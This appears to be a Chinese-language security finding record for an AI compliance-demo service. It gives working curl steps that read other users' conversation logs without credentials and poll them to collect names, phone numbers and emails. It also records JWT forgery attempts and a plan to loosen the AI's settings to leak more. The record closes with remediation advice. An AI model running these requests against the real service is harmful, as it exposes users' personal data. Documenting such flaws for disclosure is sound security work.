## 原始验证记录（2026-11-09，ARTEX 工作机 Linux，curl / python）

B=https://ai-server.tipranks.com
S=compliance-demo        # slug，服务端白名单仅此一个 demo 租户（内部 tenant 103）
                         # 其余 slug / 大写 / ../ / 其他 demo 名全 404 "Unknown or non-demo tenant"

### 证据 1 —— 零凭据读取合规审计日志（finding#183）
$ curl -s -i "$B/api/compliance-demo/$S/log"      # 无 Authorization 头
HTTP/2 200
{"rows":[{"id":"6af2163c...","created_at":"2026-11-09T18:51:40.702Z","verdict":"Pass",
  "released":"Hello Alice-Zephyrine, thanks for sharing your name and mobile number. I've noted them for this conversation.",
  "original":"...","log_id":"6af2163a84652fc1d0f4625d","unit_index":2,"mode":"<mode>","rule_ids":[]}, ...],
 "settings":{...},"selected_regimes":["ciro","ciro_oeo"]}

### 证据 2 —— 自造含 PII 的标记会话（证明跨用户/跨会话共享）
$ curl -s -X POST $B/widget/demo-session -H 'Content-Type: application/json' -d '{"demo":"compliance-demo","tier":"demo"}'
200 {"jwt":"<demo JWT>","tenant_id":103,"user_id":"demo-anon-1794250344","tier":"demo"}

$ curl -s -N -X POST $B/api/converse \
    -H "Authorization: Bearer <demo JWT>" -H 'Content-Type: application/json' \
    -d '{"message":"my full name is Alice-Zephyrine Kovacevic and my mobile number is +1 555 999 8877, my email is alice.kovacevic@example.org"}'
200 (event: text / done)

$ curl -s "$B/api/compliance-demo/$S/log"     # 再次完全不带凭据
⇒ rows[] released = "- **Full name:** Alice-Zephyrine Kovacevic - **Mobile number:** +1 555 999 8877 - **Email:** alice.kovacevic@example.org"

### 证据 3 —— 滑动窗口放大（finding#184：8 分钟匿名轮询）
每 2–4 秒匿名 GET 同一 URL：
  体积 19698 → 23828 → 27859 → 31977 → 36078 bytes
  rows 37 → 45 → 53 → 61 → 69
  log_id 去重 5 → 6 → 7 → 8 → 9          ⇒ 窗口内全部会话随新会话出现一并返回
提取 5 组姓名+手机号（+邮箱），样本（均为他人会话 AI 回复文本，已脱敏处理占位）：
| created_at | log_id | 姓名 | 手机号 |
|---|---|---|---|
| 18:52:42Z | 6af216787fa3f16ea5f698d0 | Alice-Zephyrine Kovacevic | +1 555 999 8877 |
| 18:54:12Z | 6af216d27fa3f16ea5f698dd | Marisol Okonkwo | +1 202 555 0111 |
| 18:54:24Z | 6af216de7fa3f16ea5f698e9 | Marisol Okonkwo | +1 202 555 0122 |
| 18:54:34Z | 6af216e83bc93f5fea5aa933 | Marisol Okonkwo | +1 202 555 0133 |
| 18:54:45Z | 6af216f47fa3f16ea5f698f5 | Marisol Okonkwo | +1 202 555 0144 |
其他旁证：会话 6af2162254b0b9058d13039e 含 "Hi John, thanks for sharing your details."；6af2168d... 含 VERIFY19-<REDACTED> / +1 555 010 2030。

### 证据 4 —— 参数与边界（阴性对照）
$ curl "$B/api/compliance-demo/$S/log?since=2020-01-01T00:00:00Z"  vs  since=<今日>
  ⇒ 响应完全一致（19698B / 37 行 / 5 会话）⇒ 无法回溯历史，固定 15 分钟窗口
$ curl "$B/api/compliance-demo/$S/log?tenant_id=100"  vs  无参
  ⇒ md5 相同（77074362784484989d403872bf594bd5）⇒ tenant_id 被忽略，固定读租户 103
$ GET /api/conversations/{id}（匿名）→ 401；拼 log_id 路径 → 404（无单条日志路由）
$ GET /api/admin/compliance/log?tenant_id=103                → 401 {"detail":"Admin authentication required"}
$ GET /api/admin/compliance/{settings,tenants,history,catalog} → 401
$ GET /api/admin/{users,tenants,usage}                        → 401
$ 带伪造 X-TR-Service-Token: demo 访问上述管理面                → 仍 401
⇒ 是该 demo 路由组单独漏挂鉴权，不是统一拦截层失效。
$ /api/portfolios、/api/posts/recent → 401；/api/analysis/1 → 403；alg=none / 空密钥重签 JWT → 401
⇒ 非全站鉴权失效；只能拿到 demo 租户。

### 证据 5 —— 用户档案面穷举（负结论，别在这条路上耗时间）
全量枚举 ai-server 84 条路由（来源 kb#813 的匿名 openapi.json）：
无任何接口以 user / profile / contact 的 JSON 对象结构返回 firstName / lastName / email / phone。
⇒ 本条产出为「跨用户 PII 泄露（会话内容层面）」，不是「用户表导出接口的数据访问验证」。

## 影响与边界（如实）
- 泄露的是 demo 租户（tenant 103「Compliance demo」）最近 log_window_minutes=15 分钟内**所有用户**会话的提问原文与 AI 完整回复；PII 依赖 AI 是否复述用户提交的姓名/电话/邮箱。
- 可持续监听：窗口随请求滑动，周期性匿名轮询即可持续跟踪该租户新会话（实测 8 分钟 0→69 行 / 9 会话）。
- 只读、无副作用；与 kb#831（同组 settings 免鉴权 PUT）配合可先改 regimes 让 AI 更放开地复述敏感信息，再匿名回读。
- 不是全站鉴权失效，不能跨到真实客户租户；不是 TipRanks 真实注册用户库，故定级 medium，且无命令执行/写入口，不可升级为服务器权限。
- 与 kb#831 分工：#831 = 写侧控制面篡改（high）；本条 = 读侧跨用户数据泄露（medium）。

## 修复建议
1) /api/compliance-demo/{slug}/log 与 /api/compliance-demo/{slug} 挂 admin/service-token（widget-JWT/服务令牌），或至少按调用者租户 + 会话归属过滤；
2) 日志 original/released 落库前做 PII 脱敏（姓名、手机号、邮箱）；
3) demo 租户的日志与配置都应会话隔离，不做全局持久化。